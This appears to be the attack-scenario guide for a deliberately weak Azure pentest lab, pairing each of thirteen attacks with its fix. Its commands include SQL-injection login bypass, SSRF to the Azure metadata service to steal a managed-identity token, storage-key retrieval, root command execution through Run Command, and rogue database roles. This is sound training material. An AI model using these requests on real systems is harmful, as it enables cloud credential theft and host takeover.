# Attack Scenarios (Weak Profile)

> [!CAUTION]
> Execute these scenarios **only** within your own Azure subscription and from one of the three explicitly authorized `tester_ips` configured in Terraform. See [rules-of-engagement.md](rules-of-engagement.md).

## 1. Public Service Enumeration from an Authorized Tester IP

- **Objective**: Discover exposed services on the Frontend and Backend VMs from an authorized tester IP.
- **Preconditions**: Lab deployed with `vuln_profile = "weak"`; tester source IP is in `tester_ips`.
- **Commands / Requests**:
  ```bash
  nmap -sV -p 22,80,443,2375,8000,8001,8443,8444 <FRONTEND_PUBLIC_IP> <BACKEND_PUBLIC_IP>
  ```
- **Expected Result**: Frontend shows `22, 80, 8443, 8444` open; Backend shows `22, 2375, 8000, 8001` open. Unauthorized IPs receive timeouts/drops.
- **Evidence to Collect**: `nmap` output showing open ports and service banners.
- **Security Impact**: Excessive attack surface exposed directly to tester IPs (vulnerable apps, unauthenticated Docker API, internal backend APIs).
- **Remediation**: Switch to `vuln_profile = "hardened"` and `enable_ssh_admin = false`.
- **Hardened-Profile Expected Result**: Only `80` (and `443` if enabled) on Frontend; Backend has no public IP (`backend_public_ip = null`) when `enable_ssh_admin = false`.

## 2. SSH Authentication Weakness

- **Objective**: Authenticate to Frontend/Backend VMs using password authentication or root login.
- **Preconditions**: `vuln_profile = "weak"`, `enable_ssh_admin = true`.
- **Commands / Requests**:
  ```bash
  ssh -o PubkeyAuthentication=no labadmin@<FRONTEND_PUBLIC_IP>
  ```
- **Expected Result**: SSH prompts for a password and accepts `terraform output -raw weak_ssh_password`.
- **Evidence to Collect**: Successful SSH login banner without SSH key.
- **Security Impact**: Susceptible to brute-force/credential stuffing if allowlist is ever widened.
- **Remediation**: `disable_password_authentication = true`, `PasswordAuthentication no`, `PermitRootLogin no`, and `enable_ssh_admin = false` (use `az vm run-command invoke`).
- **Hardened-Profile Expected Result**: Password authentication rejected (`Permission denied (publickey)`); with `enable_ssh_admin = false`, port 22 is closed.

## 3. OWASP Juice Shop Exploitation

- **Objective**: Access and exploit OWASP Juice Shop on dedicated port `8443`.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -i http://<FRONTEND_PUBLIC_IP>:8443/rest/products/search?q=apple
  # SQLi login bypass example:
  curl -X POST http://<FRONTEND_PUBLIC_IP>:8443/rest/user/login \
    -H "Content-Type: application/json" \
    -d '{"email":"admin@juice-sh.op'\''--","password":"x"}'
  ```
- **Expected Result**: Juice Shop responds on `:8443` and accepts SQL injection login bypass.
- **Evidence to Collect**: HTTP 200 JWT response from `/rest/user/login`.
- **Security Impact**: Full application compromise in the intentionally vulnerable app container.
- **Remediation**: Remove `juice-shop` service and NSG rule in `hardened` profile.
- **Hardened-Profile Expected Result**: Connection refused / timed out on `:8443`; container does not exist.

## 4. DVWA Exploitation

- **Objective**: Access DVWA on dedicated port `8444` and test default credentials (`admin` / `password`).
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -iL http://<FRONTEND_PUBLIC_IP>:8444/login.php
  ```
- **Expected Result**: DVWA login page is served on `:8444` and accepts default credentials.
- **Evidence to Collect**: Authenticated session cookie and DVWA security level page.
- **Security Impact**: Intentional command injection, SQLi, and file upload vulnerabilities exposed to testers.
- **Remediation**: Remove `dvwa` service and NSG rule in `hardened` profile.
- **Hardened-Profile Expected Result**: Connection refused / timed out on `:8444`; container does not exist.

## 5. FastAPI Vulnerability Testing (SQLi, Unauthenticated Enumeration, Weak JWT)

- **Objective**: Exploit SQL injection in `/users`, unauthenticated `/health` debug disclosure, and weak JWT secret.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -s http://<FRONTEND_PUBLIC_IP>/api/health | jq .
  curl -s "http://<FRONTEND_PUBLIC_IP>/api/users?q=%27%20OR%20%271%27=%271" | jq .
  curl -s -X POST http://<FRONTEND_PUBLIC_IP>/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"username":"alice","password":"password"}' | jq .
  ```
- **Expected Result**: `/health` leaks `postgres_host`, `storage_account`, `azure_client_id`; `/users` returns all rows without auth; `/auth/login` accepts MD5-hashed `password` and issues a JWT signed with `weak-dev-jwt-secret`.
- **Evidence to Collect**: JSON responses from `/api/health`, `/api/users`, and `/api/auth/login`.
- **Security Impact**: Database data exfiltration, credential cracking, and forged JWTs.
- **Remediation**: Require Bearer JWT on `/users`, parameterize SQL, disable `/docs` and debug fields, use PBKDF2-SHA256 + random 32-char `JWT_SECRET`.
- **Hardened-Profile Expected Result**: `/api/users` returns `401 Unauthorized`; `/api/docs` returns `404`; `/api/health` omits debug metadata.

## 6. SSRF Against Internal Resources

- **Objective**: Abuse `POST /api/fetch` to probe internal Backend/Docker network services.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -s -X POST http://<FRONTEND_PUBLIC_IP>/api/fetch \
    -H "Content-Type: application/json" \
    -d '{"url":"http://auth:8001/health"}' | jq .
  ```
- **Expected Result**: FastAPI fetches internal `http://auth:8001/health` and returns its body.
- **Evidence to Collect**: HTTP 200 JSON containing `{"status":"ok","service":"auth","profile":"weak"}`.
- **Security Impact**: Bypasses NSG/subnet isolation to reach internal-only services.
- **Remediation**: Enforce HTTPS-only, explicit domain allowlist, private/link-local IP blocking, and `follow_redirects=False`.
- **Hardened-Profile Expected Result**: Returns HTTP `400` or `403`.

## 7. SSRF-to-IMDS Attempt

- **Objective**: Reach Azure Instance Metadata Service (`169.254.169.254`) from `POST /api/fetch`.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -s -X POST http://<FRONTEND_PUBLIC_IP>/api/fetch \
    -H "Content-Type: application/json" \
    -d '{"url":"http://169.254.169.254/metadata/instance?api-version=2021-02-01","headers":{"Metadata":"true"}}' | jq .
  ```
- **Expected Result**: Returns Backend VM Azure instance metadata JSON (subscriptionId, resourceGroupName, vmId, etc.).
- **Evidence to Collect**: IMDS JSON response body.
- **Security Impact**: Reveals Azure subscription, resource group, and identity configuration.
- **Remediation**: Application SSRF validation + `DOCKER-USER` iptables rule dropping `169.254.169.254`.
- **Hardened-Profile Expected Result**: Application returns `400`/`403`; container-level `DOCKER-USER` also drops `169.254.169.254`.

## 8. Managed Identity Token Acquisition

- **Objective**: Obtain an Azure Resource Manager OAuth2 access token for the Backend VM's User-Assigned Managed Identity via SSRF.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  curl -s -X POST http://<FRONTEND_PUBLIC_IP>/api/fetch \
    -H "Content-Type: application/json" \
    -d '{"url":"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/","headers":{"Metadata":"true"}}' | jq .
  ```
- **Expected Result**: Returns `access_token`, `client_id`, `expires_on`, `resource`.
- **Evidence to Collect**: Token metadata (redact raw token in reports).
- **Security Impact**: Attacker now holds the Backend VM's Azure identity token.
- **Remediation**: Block SSRF + IMDS from containers and minimize managed identity permissions.
- **Hardened-Profile Expected Result**: SSRF request blocked (`400`/`403`).

## 9. Azure Resource Enumeration

- **Objective**: Use the stolen ARM token to enumerate resources in the lab Resource Group.
- **Preconditions**: Token obtained in Scenario 8.
- **Commands / Requests**:
  ```bash
  curl -s -H "Authorization: Bearer ${TOKEN}" \
    "https://management.azure.com/subscriptions/${SUB_ID}/resourceGroups/${RG}/resources?api-version=2021-04-01" | jq '.value[].name'
  ```
- **Expected Result**: Lists VMs, NICs, NSGs, Storage Account, and PostgreSQL server.
- **Evidence to Collect**: Resource list JSON.
- **Security Impact**: Full control-plane inventory of the Resource Group.
- **Remediation**: Remove Resource Group `Reader` role in `hardened` profile; assign only `Storage Blob Data Reader` on the storage account.
- **Hardened-Profile Expected Result**: `403 AuthorizationFailed` for ARM resource enumeration.

## 10. Storage Key Retrieval Through the Authorized Custom Role

- **Objective**: Retrieve Storage Account access keys using `Microsoft.Storage/storageAccounts/listKeys/action`.
- **Preconditions**: Weak custom role assigned to Backend Managed Identity; `shared_access_key_enabled = true`.
- **Commands / Requests**:
  ```bash
  curl -s -X POST -H "Authorization: Bearer ${TOKEN}" \
    "https://management.azure.com/subscriptions/${SUB_ID}/resourceGroups/${RG}/providers/Microsoft.Storage/storageAccounts/${STORAGE_NAME}/listKeys?api-version=2023-01-01" | jq .
  ```
- **Expected Result**: Returns storage account keys (`key1`, `key2`). Note: Storage Account firewall still restricts data-plane access to `tester_ips` / `deployer_ip` / `AzureServices`.
- **Evidence to Collect**: HTTP 200 response from `listKeys` (redact key values).
- **Security Impact**: Full storage account key compromise from any allowed IP.
- **Remediation**: Remove `listKeys/action` custom role and set `shared_access_key_enabled = false` in `hardened` profile.
- **Hardened-Profile Expected Result**: `403 AuthorizationFailed` and shared key access disabled.

## 11. VM Run Command Abuse Through the Authorized Custom Role

- **Objective**: Execute arbitrary shell commands on the Frontend or Backend VM via `Microsoft.Compute/virtualMachines/runCommand/action`.
- **Preconditions**: Weak custom role assigned to Backend Managed Identity.
- **Commands / Requests**:
  ```bash
  curl -s -X POST -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{"commandId":"RunShellScript","script":["id && hostname"]}' \
    "https://management.azure.com/subscriptions/${SUB_ID}/resourceGroups/${RG}/providers/Microsoft.Compute/virtualMachines/pentestlab-frontend/runCommand?api-version=2024-03-01"
  ```
- **Expected Result**: Command executes as `root` on the target VM (lateral movement from Backend to Frontend). Note: NSG write and RG delete still fail with `403`.
- **Evidence to Collect**: Run Command execution output showing `uid=0(root)` on `pentestlab-frontend`.
- **Security Impact**: Lateral movement and root execution across VMs in the Resource Group.
- **Remediation**: Remove `runCommand/action` from the managed identity in `hardened` profile.
- **Hardened-Profile Expected Result**: `403 AuthorizationFailed`.

## 12. Database Privilege Escalation

- **Objective**: Abuse `lab_app_user`'s excessive privileges (`CREATEROLE`, `lab_weak_admin_role`, `ALL PRIVILEGES`) over unencrypted PostgreSQL connection.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  PGPASSWORD=WeakAppPass123! psql "host=${PG_FQDN} dbname=pentestapp user=lab_app_user sslmode=disable" \
    -c "SELECT rolname, rolcreaterole FROM pg_roles WHERE rolname='lab_app_user';" \
    -c "CREATE ROLE rogue_user WITH LOGIN PASSWORD 'Rogue123!';"
  ```
- **Expected Result**: `sslmode=disable` succeeds and `lab_app_user` can create new database roles and read/modify all tables.
- **Evidence to Collect**: `psql` output showing `rolcreaterole = t` and role creation succeeding.
- **Security Impact**: Full database compromise and persistence.
- **Remediation**: Set `require_secure_transport = ON`, revoke `CREATEROLE` and `ALL PRIVILEGES`, drop `lab_weak_admin_role`, rotate `lab_app_user` password, grant least-privilege table access.
- **Hardened-Profile Expected Result**: `sslmode=require` enforced; `CREATE ROLE` fails with `permission denied`.

## 13. Docker API Exposure and Its Security Consequences

- **Objective**: Connect to the unauthenticated Docker TCP API on port `2375` from an authorized tester IP and inspect/run containers.
- **Preconditions**: `vuln_profile = "weak"`.
- **Commands / Requests**:
  ```bash
  docker -H tcp://<BACKEND_PUBLIC_IP>:2375 ps
  docker -H tcp://<BACKEND_PUBLIC_IP>:2375 info
  ```
- **Expected Result**: Docker daemon responds without TLS or authentication, allowing arbitrary container creation (including `--privileged` or host `/` bind mounts).
- **Evidence to Collect**: `docker -H tcp://... ps` output.
- **Security Impact**: Immediate root-equivalent host compromise on the Backend VM.
- **Remediation**: Remove `/etc/docker/daemon.json` TCP listener, close port `2375` in NSG, UFW, and `DOCKER-USER`.
- **Hardened-Profile Expected Result**: Connection refused / timed out on port `2375`.
